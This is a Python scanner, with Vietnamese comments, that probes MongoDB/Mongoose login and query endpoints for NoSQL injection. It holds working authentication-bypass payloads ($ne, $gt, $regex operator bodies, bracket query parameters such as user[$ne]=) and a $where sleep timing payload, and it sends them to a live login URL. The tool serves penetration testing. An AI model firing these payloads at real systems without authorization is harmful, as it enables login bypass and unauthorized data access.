#!/usr/bin/env python3
"""Scanner NoSQL injection cho MongoDB/Mongoose và cách truy vấn nhận toán tử từ dữ liệu người dùng.

Ba nhóm trong nguồn: toán tử nằm trong JSON body có thể thay so sánh bằng thành điều kiện rộng; query dùng cú pháp ngoặc như user[$ne] được parser biến thành object; và $where/$func tạo độ trễ khi backend có thực thi JavaScript. Khả năng xảy ra phụ thuộc parser, validation và cấu hình DB.

Tạo payload/phân loại khác biệt hoặc độ trễ là phần có unit test không dùng mạng; scan_login() gửi request. Chênh lệch phản hồi chỉ là tín hiệu, cần xác minh đã vượt quyền thật.

Cách dùng:
  tools/nosqli_scanner.py --login https://t/api/login --user-field email --pass-field password
  tools/nosqli_scanner.py --login https://t/api/login --baseline-user a@a.co --baseline-pass wrong
  tools/nosqli_scanner.py --query 'https://t/api/items?id=1'
"""
from __future__ import annotations

import argparse
import json
import os
import sys
import time
import urllib.error
import urllib.request
from dataclasses import dataclass

_REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if _REPO not in sys.path:
    sys.path.insert(0, _REPO)
from tools.safe_http import safe_urlopen  # noqa: E402

USER_AGENT = "poirot/nosqli_scanner"

# Toán tử thử điều kiện khớp rộng hoặc luôn đúng.
_AUTH_OPERATORS = [
    {"$ne": None},
    {"$ne": ""},
    {"$gt": ""},
    {"$gte": ""},
    {"$regex": ".*"},
    {"$exists": True},
]


def auth_bypass_bodies(user_field: str, pass_field: str) -> list[dict]:
    """Tạo JSON body nhằm thay điều kiện bằng của username/password."""
    bodies: list[dict] = []
    for op in _AUTH_OPERATORS:
        bodies.append({user_field: dict(op), pass_field: dict(op)})
    # Giữ username đã biết, thử điều kiện rộng cho mật khẩu.
    bodies.append({user_field: "admin", pass_field: {"$ne": ""}})
    # $where luôn đúng, cần backend bật thực thi JavaScript phù hợp.
    bodies.append({user_field: {"$gt": ""}, pass_field: {"$gt": ""}})
    return bodies


def query_string_payloads(param: str) -> list[str]:
    """Tạo toán tử bằng cú pháp ngoặc cho parser kiểu Express/qs."""
    return [
        f"{param}[$ne]=",
        f"{param}[$ne]=0",
        f"{param}[$gt]=",
        f"{param}[$regex]=.*",
        f"{param}[$exists]=true",
    ]


def where_sleep_body(user_field: str, pass_field: str, ms: int = 5000) -> dict:
    """Payload $where có độ trễ để kiểm tra tín hiệu thực thi JavaScript phía server."""
    return {
        user_field: "admin",
        pass_field: {"$where": f"sleep({ms})"},
    }


@dataclass
class NoSqlFinding:
    url: str
    technique: str
    payload: str
    evidence: str
    severity: str = "HIGH"

    def as_dict(self) -> dict:
        return {
            "url": self.url, "technique": self.technique, "payload": self.payload,
            "evidence": self.evidence, "severity": self.severity,
        }


def classify_differential(
    baseline_status: int, baseline_len: int,
    test_status: int, test_len: int,
) -> bool:
    """Trả True khi phản hồi có dấu hiệu vượt xác thực theo heuristic: mốc credential sai trả 401/403 hoặc body lỗi, còn test chuyển sang 200/302 hay độ dài thay đổi đáng kể. Dấu hiệu này chưa tự chứng minh đăng nhập thành công."""
    if baseline_status in (401, 403) and test_status in (200, 302, 301):
        return True
    if baseline_status == test_status and abs(test_len - baseline_len) > max(64, baseline_len * 0.25):
        return True
    return False


def classify_timing(baseline_ms: float, test_ms: float, sleep_ms: int = 5000) -> bool:
    """Trả True khi payload sleep làm phản hồi chậm đủ mức tiêu chí."""
    return test_ms - baseline_ms >= sleep_ms * 0.7


def _post_json(url: str, body: dict, timeout: int) -> tuple[int, int, float]:
    """POST JSON; trả status, độ dài body và thời gian mili giây."""
    data = json.dumps(body).encode()
    req = urllib.request.Request(
        url, data=data, method="POST",
        headers={"User-Agent": USER_AGENT, "Content-Type": "application/json"},
    )
    t0 = time.monotonic()
    try:
        with safe_urlopen(req, timeout=timeout) as resp:
            n = len(resp.read())
            return resp.status, n, (time.monotonic() - t0) * 1000
    except urllib.error.HTTPError as e:
        n = len(e.read()) if hasattr(e, "read") else 0
        return e.code, n, (time.monotonic() - t0) * 1000
    except (urllib.error.URLError, TimeoutError, ConnectionError):
        return 0, 0, (time.monotonic() - t0) * 1000


def scan_login(
    url: str, user_field: str, pass_field: str,
    baseline_user: str = "nouser@example.invalid",
    baseline_pass: str = "definitely-wrong-pw",
    timeout: int = 20,
) -> list[NoSqlFinding]:
    findings: list[NoSqlFinding] = []
    b_status, b_len, b_ms = _post_json(
        url, {user_field: baseline_user, pass_field: baseline_pass}, timeout
    )
    for body in auth_bypass_bodies(user_field, pass_field):
        t_status, t_len, _ = _post_json(url, body, timeout)
        if classify_differential(b_status, b_len, t_status, t_len):
            findings.append(NoSqlFinding(
                url, "operator-auth-bypass", json.dumps(body),
                f"baseline {b_status}/{b_len}B -> payload {t_status}/{t_len}B",
            ))
    # Đối chiếu độ trễ của $where.
    _, _, w_ms = _post_json(url, where_sleep_body(user_field, pass_field), timeout)
    if classify_timing(b_ms, w_ms):
        findings.append(NoSqlFinding(
            url, "where-sleep-blind", '{"$where":"sleep(5000)"}',
            f"baseline {b_ms:.0f}ms -> $where {w_ms:.0f}ms", "CRITICAL",
        ))
    return findings


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description="NoSQL injection scanner")
    ap.add_argument("--login", help="login endpoint URL (JSON body)")
    ap.add_argument("--user-field", default="username")
    ap.add_argument("--pass-field", default="password")
    ap.add_argument("--baseline-user", default="nouser@example.invalid")
    ap.add_argument("--baseline-pass", default="definitely-wrong-pw")
    ap.add_argument("--query", help="GET URL — prints bracket-injection variants to try")
    ap.add_argument("--timeout", type=int, default=20)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args(argv)

    if not args.login and not args.query:
        ap.error("provide --login <url> or --query <url>")

    findings: list[NoSqlFinding] = []
    if args.login:
        findings = scan_login(
            args.login, args.user_field, args.pass_field,
            args.baseline_user, args.baseline_pass, args.timeout,
        )
        if not args.json:
            if findings:
                for f in findings:
                    print(f"[{f.severity}] NoSQLi ({f.technique}): {f.url}")
                    print(f"    payload:  {f.payload}")
                    print(f"    evidence: {f.evidence}")
            else:
                print(f"[ok] {args.login} — no NoSQL injection detected")

    if args.query:
        # Chèn ngoặc vào tham số GET chưa tự xác nhận được khi thiếu baseline
        # đã biết; in các biến thể để người kiểm thử so sánh thủ công.
        from urllib.parse import urlparse, parse_qs
        params = list(parse_qs(urlparse(args.query).query).keys()) or ["id"]
        print(f"# bracket-injection variants for {args.query}")
        for p in params:
            for v in query_string_payloads(p):
                print(f"  {v}")

    if args.json:
        print(json.dumps([f.as_dict() for f in findings], indent=2))
    return 2 if findings else 0


if __name__ == "__main__":
    sys.exit(main())
